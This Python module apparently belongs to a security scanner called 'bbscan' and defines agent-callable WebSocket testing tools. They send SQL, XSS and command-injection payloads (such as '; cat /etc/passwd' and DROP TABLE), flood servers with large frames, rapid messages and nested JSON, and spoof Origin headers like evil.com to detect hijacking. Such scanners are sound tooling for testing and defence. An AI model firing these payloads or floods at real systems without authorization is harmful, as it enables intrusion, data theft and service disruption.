"""WebSocket security testing tools for bbscan."""

import json
import time

try:
    import websockets
    import websockets.sync.client
    HAS_WEBSOCKETS = True
except ImportError:
    HAS_WEBSOCKETS = False

from .tools import _get_auth_config


WEBSOCKET_TOOL_DEFINITIONS = [
    {
        "name": "ws_connect_test",
        "description": (
            "Test WebSocket endpoint connectivity and handshake. "
            "Checks if ws:// or wss:// endpoint accepts connections, with and without auth. "
            "Reports protocol, extensions, and subprotocols negotiated during the handshake."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "WebSocket URL (ws:// or wss://)",
                },
            },
            "required": ["url"],
        },
    },
    {
        "name": "ws_injection_test",
        "description": (
            "Send injection payloads through WebSocket messages. "
            "Tests for SQLi, XSS, and command injection via WebSocket frames. "
            "Sends JSON and text payloads and analyzes responses for signs of vulnerability."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "WebSocket URL (ws:// or wss://)",
                },
                "message_format": {
                    "type": "string",
                    "description": "Format of messages to send: 'json' or 'text'",
                    "default": "json",
                },
                "field": {
                    "type": "string",
                    "description": "JSON field name to inject payloads into (used when message_format is 'json')",
                    "default": "message",
                },
            },
            "required": ["url"],
        },
    },
    {
        "name": "ws_auth_test",
        "description": (
            "Test WebSocket authentication enforcement. "
            "Connects without credentials and attempts to send messages. "
            "Checks if the server enforces auth on the WS connection and on individual messages."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "WebSocket URL (ws:// or wss://)",
                },
            },
            "required": ["url"],
        },
    },
    {
        "name": "ws_dos_test",
        "description": (
            "Test WebSocket for DoS vulnerabilities. "
            "Sends large frames, rapid messages, and deeply nested JSON "
            "to check if the server enforces resource limits."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "WebSocket URL (ws:// or wss://)",
                },
                "max_messages": {
                    "type": "integer",
                    "description": "Maximum number of rapid messages to send",
                    "default": 100,
                },
            },
            "required": ["url"],
        },
    },
    {
        "name": "ws_hijack_test",
        "description": (
            "Test for Cross-Site WebSocket Hijacking (CSWSH). "
            "Checks if the server validates the Origin header on WebSocket upgrade requests. "
            "If the server accepts connections from arbitrary origins, it may be vulnerable to CSWSH."
        ),
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "WebSocket URL (ws:// or wss://)",
                },
            },
            "required": ["url"],
        },
    },
]


def _get_auth():
    config = _get_auth_config()
    return dict(config.get("headers", {})), dict(config.get("cookies", {}))


def _check_ws_available():
    if not HAS_WEBSOCKETS:
        return {
            "error": (
                "The 'websockets' library is not installed. "
                "Install it with: pip install websockets"
            ),
            "findings": [],
        }
    return None


def _build_extra_headers(headers, cookies):
    """Build additional_headers dict for websockets from auth headers and cookies."""
    extra = dict(headers) if headers else {}
    if cookies:
        cookie_str = "; ".join(f"{k}={v}" for k, v in cookies.items())
        if "cookie" in {k.lower() for k in extra}:
            # Append to existing cookie header
            for k in list(extra.keys()):
                if k.lower() == "cookie":
                    extra[k] = extra[k] + "; " + cookie_str
                    break
        else:
            extra["Cookie"] = cookie_str
    return extra


def ws_connect_test(url: str) -> dict:
    """Test WebSocket endpoint connectivity and handshake."""
    err = _check_ws_available()
    if err:
        return err

    headers, cookies = _get_auth()
    extra_headers = _build_extra_headers(headers, cookies)
    findings = []

    # Test 1: Connect with auth
    auth_result = {"test": "connect_with_auth", "success": False}
    try:
        ws = websockets.sync.client.connect(
            url,
            additional_headers=extra_headers,
            open_timeout=10,
            close_timeout=5,
        )
        auth_result["success"] = True
        auth_result["subprotocol"] = ws.subprotocol
        auth_result["response_headers"] = dict(ws.response.headers) if ws.response else {}

        # Try to extract protocol and extensions from response headers
        resp_headers = auth_result["response_headers"]
        auth_result["extensions"] = resp_headers.get("Sec-WebSocket-Extensions", None)
        auth_result["protocol"] = resp_headers.get("Sec-WebSocket-Protocol", None)
        auth_result["server"] = resp_headers.get("Server", None)

        ws.close()
    except Exception as e:
        auth_result["error"] = str(e)

    # Test 2: Connect without auth
    noauth_result = {"test": "connect_without_auth", "success": False}
    try:
        ws = websockets.sync.client.connect(
            url,
            open_timeout=10,
            close_timeout=5,
        )
        noauth_result["success"] = True
        noauth_result["subprotocol"] = ws.subprotocol
        noauth_result["response_headers"] = dict(ws.response.headers) if ws.response else {}
        ws.close()

        if auth_result["success"]:
            findings.append({
                "type": "ws_no_auth_required",
                "severity": "MEDIUM",
                "issue": "WebSocket endpoint accepts connections without authentication credentials",
            })
    except Exception as e:
        noauth_result["error"] = str(e)

    if not auth_result["success"] and not noauth_result["success"]:
        findings.append({
            "type": "ws_connection_failed",
            "severity": "INFO",
            "issue": "Could not connect to WebSocket endpoint with or without auth",
            "auth_error": auth_result.get("error", ""),
            "noauth_error": noauth_result.get("error", ""),
        })

    return {
        "url": url,
        "auth_connection": auth_result,
        "noauth_connection": noauth_result,
        "findings": findings,
    }


def ws_injection_test(url: str, message_format: str = "json", field: str = "message") -> dict:
    """Send injection payloads through WebSocket messages."""
    err = _check_ws_available()
    if err:
        return err

    headers, cookies = _get_auth()
    extra_headers = _build_extra_headers(headers, cookies)
    findings = []

    injection_payloads = {
        "sqli": [
            "' OR '1'='1",
            "' OR 1=1--",
            "\" OR 1=1--",
            "'; DROP TABLE users;--",
            "' UNION SELECT NULL,NULL,NULL--",
            "1' AND SLEEP(3)--",
        ],
        "xss": [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg onload=alert(1)>",
            "'\"><script>alert(document.cookie)</script>",
            "javascript:alert(1)",
        ],
        "cmdi": [
            "; id",
            "| id",
            "$(id)",
            "`id`",
            "; cat /etc/passwd",
            "& whoami",
        ],
    }

    error_indicators = {
        "sqli": ["sql", "syntax", "mysql", "postgresql", "sqlite", "oracle",
                 "ORA-", "unterminated", "quoted string", "SQLSTATE", "pg_"],
        "xss": ["<script>", "onerror=", "alert(1)", "<svg", "<img"],
        "cmdi": ["root:", "uid=", "bin/", "www-data", "command not found"],
    }

    for attack_type, payloads in injection_payloads.items():
        for payload in payloads:
            try:
                ws = websockets.sync.client.connect(
                    url,
                    additional_headers=extra_headers,
                    open_timeout=10,
                    close_timeout=5,
                )

                if message_format == "json":
                    msg = json.dumps({field: payload})
                else:
                    msg = payload

                ws.send(msg)

                try:
                    response = ws.recv(timeout=5)
                except TimeoutError:
                    ws.close()
                    continue

                ws.close()

                resp_lower = response.lower() if isinstance(response, str) else response.decode("utf-8", errors="replace").lower()

                for indicator in error_indicators.get(attack_type, []):
                    if indicator.lower() in resp_lower:
                        findings.append({
                            "type": f"ws_{attack_type}",
                            "severity": "CRITICAL" if attack_type in ("sqli", "cmdi") else "HIGH",
                            "payload": payload,
                            "field": field if message_format == "json" else None,
                            "format": message_format,
                            "evidence": indicator,
                            "response_preview": (response if isinstance(response, str) else response.decode("utf-8", errors="replace"))[:500],
                            "issue": f"WebSocket {attack_type.upper()} injection: response contains '{indicator}' after payload",
                        })
                        break

                # Check if payload is reflected (potential XSS)
                if attack_type == "xss" and payload.lower() in resp_lower:
                    findings.append({
                        "type": "ws_xss_reflection",
                        "severity": "HIGH",
                        "payload": payload,
                        "issue": "XSS payload reflected in WebSocket response without sanitization",
                        "response_preview": (response if isinstance(response, str) else response.decode("utf-8", errors="replace"))[:500],
                    })

            except Exception:
                continue

    total_payloads = sum(len(p) for p in injection_payloads.values())
    return {
        "url": url,
        "message_format": message_format,
        "field": field if message_format == "json" else None,
        "findings": findings,
        "finding_count": len(findings),
        "payloads_tested": total_payloads,
    }


def ws_auth_test(url: str) -> dict:
    """Test WebSocket authentication enforcement."""
    err = _check_ws_available()
    if err:
        return err

    headers, cookies = _get_auth()
    extra_headers = _build_extra_headers(headers, cookies)
    findings = []

    # Test 1: Connect without any credentials
    unauth_connect = False
    try:
        ws = websockets.sync.client.connect(
            url,
            open_timeout=10,
            close_timeout=5,
        )
        unauth_connect = True

        # Test 2: Try sending messages without auth
        test_messages = [
            json.dumps({"action": "ping"}),
            json.dumps({"action": "list"}),
            json.dumps({"action": "get", "id": "1"}),
            "ping",
            "help",
        ]

        unauth_responses = []
        for msg in test_messages:
            try:
                ws.send(msg)
                response = ws.recv(timeout=5)
                resp_text = response if isinstance(response, str) else response.decode("utf-8", errors="replace")
                unauth_responses.append({
                    "sent": msg,
                    "received": resp_text[:500],
                    "accepted": True,
                })
            except TimeoutError:
                unauth_responses.append({"sent": msg, "accepted": False, "reason": "timeout"})
            except Exception as e:
                unauth_responses.append({"sent": msg, "accepted": False, "reason": str(e)})

        ws.close()

        accepted_count = sum(1 for r in unauth_responses if r.get("accepted"))

        if accepted_count > 0:
            findings.append({
                "type": "ws_no_auth",
                "severity": "HIGH",
                "issue": (
                    f"WebSocket accepts unauthenticated connections AND processes messages. "
                    f"{accepted_count}/{len(test_messages)} messages got responses without credentials."
                ),
                "responses": unauth_responses,
            })
        else:
            findings.append({
                "type": "ws_connect_no_message_auth",
                "severity": "MEDIUM",
                "issue": "WebSocket accepts unauthenticated connections but did not respond to test messages",
            })

    except Exception as e:
        # Connection refused without auth - good
        findings.append({
            "type": "ws_auth_enforced_on_connect",
            "severity": "INFO",
            "issue": f"WebSocket correctly rejects unauthenticated connections: {e}",
        })

    # Test 3: Connect with auth, then compare behavior
    auth_responses = []
    if extra_headers:
        try:
            ws = websockets.sync.client.connect(
                url,
                additional_headers=extra_headers,
                open_timeout=10,
                close_timeout=5,
            )

            test_messages_auth = [
                json.dumps({"action": "ping"}),
                json.dumps({"action": "list"}),
            ]

            for msg in test_messages_auth:
                try:
                    ws.send(msg)
                    response = ws.recv(timeout=5)
                    resp_text = response if isinstance(response, str) else response.decode("utf-8", errors="replace")
                    auth_responses.append({
                        "sent": msg,
                        "received": resp_text[:500],
                        "accepted": True,
                    })
                except TimeoutError:
                    auth_responses.append({"sent": msg, "accepted": False, "reason": "timeout"})
                except Exception as e:
                    auth_responses.append({"sent": msg, "accepted": False, "reason": str(e)})

            ws.close()
        except Exception as e:
            auth_responses.append({"error": str(e)})

    return {
        "url": url,
        "unauthenticated_connection_accepted": unauth_connect,
        "authenticated_responses": auth_responses,
        "findings": findings,
        "finding_count": len(findings),
    }


def ws_dos_test(url: str, max_messages: int = 100) -> dict:
    """Test WebSocket for DoS vulnerabilities."""
    err = _check_ws_available()
    if err:
        return err

    headers, cookies = _get_auth()
    extra_headers = _build_extra_headers(headers, cookies)
    findings = []

    # Test 1: Large frame
    large_frame_result = {"test": "large_frame", "accepted": False}
    try:
        ws = websockets.sync.client.connect(
            url,
            additional_headers=extra_headers,
            open_timeout=10,
            close_timeout=5,
            max_size=2**24,  # Allow sending large frames from client side
        )
        large_payload = "A" * (1024 * 1024)  # 1 MB message
        ws.send(large_payload)
        try:
            response = ws.recv(timeout=5)
            large_frame_result["accepted"] = True
            large_frame_result["response_length"] = len(response) if response else 0
        except TimeoutError:
            large_frame_result["accepted"] = True
            large_frame_result["note"] = "No response but connection stayed open"
        ws.close()

        if large_frame_result["accepted"]:
            findings.append({
                "type": "ws_large_frame_accepted",
                "severity": "MEDIUM",
                "issue": "Server accepted a 1MB WebSocket frame without rejecting it. May lack frame size limits.",
            })
    except Exception as e:
        large_frame_result["error"] = str(e)
        large_frame_result["note"] = "Server rejected or disconnected on large frame (good)"

    # Test 2: Rapid messages (message flooding)
    rapid_result = {"test": "rapid_messages", "sent": 0, "errors": 0}
    try:
        ws = websockets.sync.client.connect(
            url,
            additional_headers=extra_headers,
            open_timeout=10,
            close_timeout=5,
        )
        start_time = time.time()
        sent = 0
        errors = 0
        for i in range(max_messages):
            try:
                ws.send(json.dumps({"action": "ping", "seq": i}))
                sent += 1
            except Exception:
                errors += 1
                break
        elapsed = time.time() - start_time
        rapid_result["sent"] = sent
        rapid_result["errors"] = errors
        rapid_result["elapsed"] = round(elapsed, 3)
        rapid_result["rate"] = round(sent / elapsed, 1) if elapsed > 0 else 0

        # Try to receive to see if connection is still alive
        try:
            ws.send("ping")
            ws.recv(timeout=3)
            rapid_result["connection_alive_after"] = True
        except Exception:
            rapid_result["connection_alive_after"] = False

        ws.close()

        if sent == max_messages and rapid_result.get("connection_alive_after"):
            findings.append({
                "type": "ws_no_rate_limit",
                "severity": "MEDIUM",
                "issue": (
                    f"Server accepted {sent} rapid messages in {rapid_result['elapsed']}s "
                    f"({rapid_result['rate']} msg/s) without rate limiting or disconnecting."
                ),
            })
    except Exception as e:
        rapid_result["error"] = str(e)

    # Test 3: Deeply nested JSON
    nested_result = {"test": "deeply_nested_json", "accepted": False}
    try:
        ws = websockets.sync.client.connect(
            url,
            additional_headers=extra_headers,
            open_timeout=10,
            close_timeout=5,
        )

        # Build deeply nested JSON (500 levels)
        depth = 500
        nested = "value"
        for i in range(depth):
            nested = {"nested": nested}
        nested_payload = json.dumps(nested)

        ws.send(nested_payload)
        try:
            response = ws.recv(timeout=5)
            nested_result["accepted"] = True
            nested_result["response_preview"] = (response if isinstance(response, str) else response.decode("utf-8", errors="replace"))[:300]
        except TimeoutError:
            nested_result["accepted"] = True
            nested_result["note"] = "No response but connection stayed open"
        ws.close()

        if nested_result["accepted"]:
            findings.append({
                "type": "ws_deep_nesting_accepted",
                "severity": "LOW",
                "issue": f"Server accepted deeply nested JSON ({depth} levels). May be vulnerable to JSON parsing DoS.",
            })
    except Exception as e:
        nested_result["error"] = str(e)
        nested_result["note"] = "Server rejected or disconnected on deeply nested JSON (good)"

    # Test 4: Many concurrent connections
    concurrent_result = {"test": "concurrent_connections", "opened": 0}
    connections = []
    try:
        for i in range(20):
            try:
                ws = websockets.sync.client.connect(
                    url,
                    additional_headers=extra_headers,
                    open_timeout=5,
                    close_timeout=2,
                )
                connections.append(ws)
                concurrent_result["opened"] += 1
            except Exception:
                break

        if concurrent_result["opened"] >= 20:
            findings.append({
                "type": "ws_no_connection_limit",
                "severity": "LOW",
                "issue": f"Server allowed {concurrent_result['opened']} concurrent WebSocket connections from the same client.",
            })
    except Exception as e:
        concurrent_result["error"] = str(e)
    finally:
        for ws in connections:
            try:
                ws.close()
            except Exception:
                pass

    return {
        "url": url,
        "large_frame": large_frame_result,
        "rapid_messages": rapid_result,
        "deeply_nested_json": nested_result,
        "concurrent_connections": concurrent_result,
        "findings": findings,
        "finding_count": len(findings),
    }


def ws_hijack_test(url: str) -> dict:
    """Test for Cross-Site WebSocket Hijacking (CSWSH)."""
    err = _check_ws_available()
    if err:
        return err

    headers, cookies = _get_auth()
    extra_headers = _build_extra_headers(headers, cookies)
    findings = []

    # Extract the legitimate origin from the URL
    from urllib.parse import urlparse
    parsed = urlparse(url)
    scheme = "https" if parsed.scheme == "wss" else "http"
    legit_origin = f"{scheme}://{parsed.netloc}"

    # Origins to test
    malicious_origins = [
        "https://evil.com",
        "https://attacker.example.com",
        "http://localhost:8080",
        "null",
        "https://subdomain.evil.com",
        f"{scheme}://{parsed.hostname}.evil.com",  # subdomain confusion
    ]

    # Test 1: Connect with legitimate origin
    legit_result = {"origin": legit_origin, "accepted": False}
    try:
        legit_headers = {**extra_headers, "Origin": legit_origin}
        ws = websockets.sync.client.connect(
            url,
            additional_headers=legit_headers,
            open_timeout=10,
            close_timeout=5,
        )
        legit_result["accepted"] = True

        # Send a test message to confirm the connection is functional
        try:
            ws.send(json.dumps({"action": "ping"}))
            response = ws.recv(timeout=5)
            legit_result["functional"] = True
            legit_result["response_preview"] = (response if isinstance(response, str) else response.decode("utf-8", errors="replace"))[:300]
        except TimeoutError:
            legit_result["functional"] = True
            legit_result["note"] = "Connection open but no response to test message"
        except Exception:
            legit_result["functional"] = False

        ws.close()
    except Exception as e:
        legit_result["error"] = str(e)

    # Test 2: Connect with each malicious origin
    origin_results = []
    for origin in malicious_origins:
        result = {"origin": origin, "accepted": False}
        try:
            mal_headers = {**extra_headers, "Origin": origin}
            ws = websockets.sync.client.connect(
                url,
                additional_headers=mal_headers,
                open_timeout=10,
                close_timeout=5,
            )
            result["accepted"] = True

            # Try to interact
            try:
                ws.send(json.dumps({"action": "ping"}))
                response = ws.recv(timeout=5)
                result["functional"] = True
                result["response_preview"] = (response if isinstance(response, str) else response.decode("utf-8", errors="replace"))[:300]
            except TimeoutError:
                result["functional"] = True
                result["note"] = "Connection open but no response"
            except Exception:
                result["functional"] = False

            ws.close()

            findings.append({
                "type": "cswsh",
                "severity": "HIGH",
                "origin": origin,
                "issue": (
                    f"Cross-Site WebSocket Hijacking: server accepted connection from "
                    f"origin '{origin}'. An attacker can hijack authenticated WebSocket "
                    f"connections from a victim's browser."
                ),
            })
        except Exception as e:
            result["error"] = str(e)

        origin_results.append(result)

    # Test 3: Connect with no Origin header at all
    no_origin_result = {"origin": "(none)", "accepted": False}
    try:
        # Remove Origin if present in extra_headers
        no_origin_headers = {k: v for k, v in extra_headers.items() if k.lower() != "origin"}
        ws = websockets.sync.client.connect(
            url,
            additional_headers=no_origin_headers,
            open_timeout=10,
            close_timeout=5,
        )
        no_origin_result["accepted"] = True
        ws.close()

        findings.append({
            "type": "cswsh_no_origin",
            "severity": "MEDIUM",
            "issue": "Server accepts WebSocket connections without an Origin header",
        })
    except Exception as e:
        no_origin_result["error"] = str(e)

    accepted_origins = [r["origin"] for r in origin_results if r["accepted"]]

    return {
        "url": url,
        "legitimate_origin": legit_result,
        "malicious_origins_tested": origin_results,
        "no_origin": no_origin_result,
        "accepted_malicious_origins": accepted_origins,
        "findings": findings,
        "finding_count": len(findings),
    }


WEBSOCKET_TOOL_HANDLERS = {
    "ws_connect_test": ws_connect_test,
    "ws_injection_test": ws_injection_test,
    "ws_auth_test": ws_auth_test,
    "ws_dos_test": ws_dos_test,
    "ws_hijack_test": ws_hijack_test,
}
